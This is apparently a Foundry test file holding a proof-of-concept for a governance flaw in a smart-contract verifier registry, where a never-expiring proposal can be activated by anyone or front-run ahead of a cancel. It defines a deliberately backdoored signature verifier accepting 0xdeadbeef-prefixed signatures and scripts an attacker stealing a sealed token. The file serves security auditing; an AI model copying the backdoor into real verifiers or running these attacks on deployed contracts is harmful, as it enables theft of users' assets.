// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";
import {IPQVerifier} from "../../src/interfaces/IPQVerifier.sol";
import {MockPQVerifier} from "../mocks/MockPQVerifier.sol";

/// A replacement Falcon verifier with a latent bug that nobody knows about when it is proposed:
/// besides every honest signature it also accepts any 40-byte signature that starts with 0xdeadbeef
/// (think: a malleability / edge-case bug published years later). It passes the registry's
/// known-answer test, because the stored answer and both of its mutants do not hit the bug.
contract LatentBugVerifier is IPQVerifier {
    MockPQVerifier public immutable honest;

    constructor(MockPQVerifier honest_) {
        honest = honest_;
    }

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool)
    {
        if (signature.length == 40 && bytes4(signature[:4]) == bytes4(0xdeadbeef)) return true;
        return honest.verify(publicKey, message, signature);
    }
}

/// PoC for "proposal-no-expiry-activate-frontruns-cancel".
///  (1) A proposal never expires: one the governor dropped (but never paid ~2-4M gas to cancel)
///      can still be switched on by anyone, years after the only review window holders were given.
///  (2) After readyAt, any address can activate before the governor's Falcon-signed cancel lands.
contract ProposalNoExpiryPoC is Base {
    Seal council; // the governor, a Seal as the README requires
    bytes councilPk = bytes("council falcon");
    address attacker = makeAddr("attacker");

    function setUp() public override {
        super.setUp();
        council = _sealFor(councilPk, bytes("council backup"));
        registry.setGovernor(address(council));
    }

    function _govCall(bytes memory data) internal view returns (Seal.Call[] memory) {
        return _call(address(registry), 0, data);
    }

    function _empty() internal pure returns (VerifierRegistry.KnownAnswer memory k) {}

    /// The attacker's "signature": only LatentBugVerifier accepts it; the honest Falcon mock does not.
    function _bugSig() internal pure returns (bytes memory) {
        return abi.encodePacked(bytes4(0xdeadbeef), bytes32(0), bytes4(0));
    }

    function test_staleProposal_noExpiry_activatedYearsLater() public {
        // Alice seals her Boy.
        Seal aliceSeal = _aliceSeal();
        _mint(address(aliceSeal), 1);
        assertTrue(boys.isSealed(1));

        // Day 0: the governor proposes V. Holders get their 30-day review window; nothing looks wrong.
        LatentBugVerifier v = new LatentBugVerifier(falcon);
        _exec(council, councilPk, _govCall(abi.encodeCall(VerifierRegistry.propose, (FALCON, address(v), _empty()))), 0);
        (, uint64 readyAt) = registry.pending(FALCON);

        // The team drops V (e.g. decides to wait for the EIP-8052 precompile) but never cancels.
        // Nobody activates it. Five years pass; V's bug is published.
        vm.warp(vm.getBlockTimestamp() + 5 * 365 days);
        (address stillPending, uint64 stillReadyAt) = registry.pending(FALCON);
        assertEq(stillPending, address(v), "proposal is still live after 5 years");
        assertEq(stillReadyAt, readyAt);
        assertGt(vm.getBlockTimestamp(), uint256(readyAt) + 4 * 365 days);

        // Under the current verifier the attacker's bug signature is useless.
        Seal.Call[] memory steal =
            _call(address(boys), 0, abi.encodeWithSignature("transferFrom(address,address,uint256)", address(aliceSeal), attacker, 1));
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory sig = _bugSig();
        vm.prank(attacker);
        vm.expectRevert(Seal.BadSignature.selector);
        aliceSeal.execute(steal, deadline, 0, alicePk, sig);

        // Any address can switch the 5-year-old proposal on, at the moment of its choosing.
        vm.prank(attacker);
        registry.activate(FALCON);
        assertEq(registry.verifierOf(FALCON), address(v), "stale proposal went live years later");

        // ...and then use V's bug to move a sealed Boy without Alice's Falcon key.
        vm.prank(attacker);
        aliceSeal.execute(steal, deadline, 0, alicePk, sig);
        assertEq(boys.ownerOf(1), attacker, "sealed Boy moved with no post-quantum signature");
    }

    function test_lateCancel_frontRunByActivate() public {
        LatentBugVerifier v = new LatentBugVerifier(falcon);
        _exec(council, councilPk, _govCall(abi.encodeCall(VerifierRegistry.propose, (FALCON, address(v), _empty()))), 0);
        (, uint64 readyAt) = registry.pending(FALCON);
        vm.warp(readyAt);

        // The governor spots the bug at readyAt and signs a cancel; it sits in the public mempool.
        Seal.Call[] memory calls = _govCall(abi.encodeCall(VerifierRegistry.cancel, (FALCON)));
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory sig = _signExec(council, councilPk, calls, deadline, 0);

        // A bot lands a cheap activate first.
        vm.prank(attacker);
        registry.activate(FALCON);

        // The governor's cancel now reverts; V is live.
        vm.prank(relayer);
        vm.expectRevert(
            abi.encodeWithSelector(
                Seal.CallFailed.selector, 0, abi.encodeWithSelector(VerifierRegistry.NothingPending.selector)
            )
        );
        council.execute(calls, deadline, 0, councilPk, sig);
        assertEq(registry.verifierOf(FALCON), address(v));
    }
}
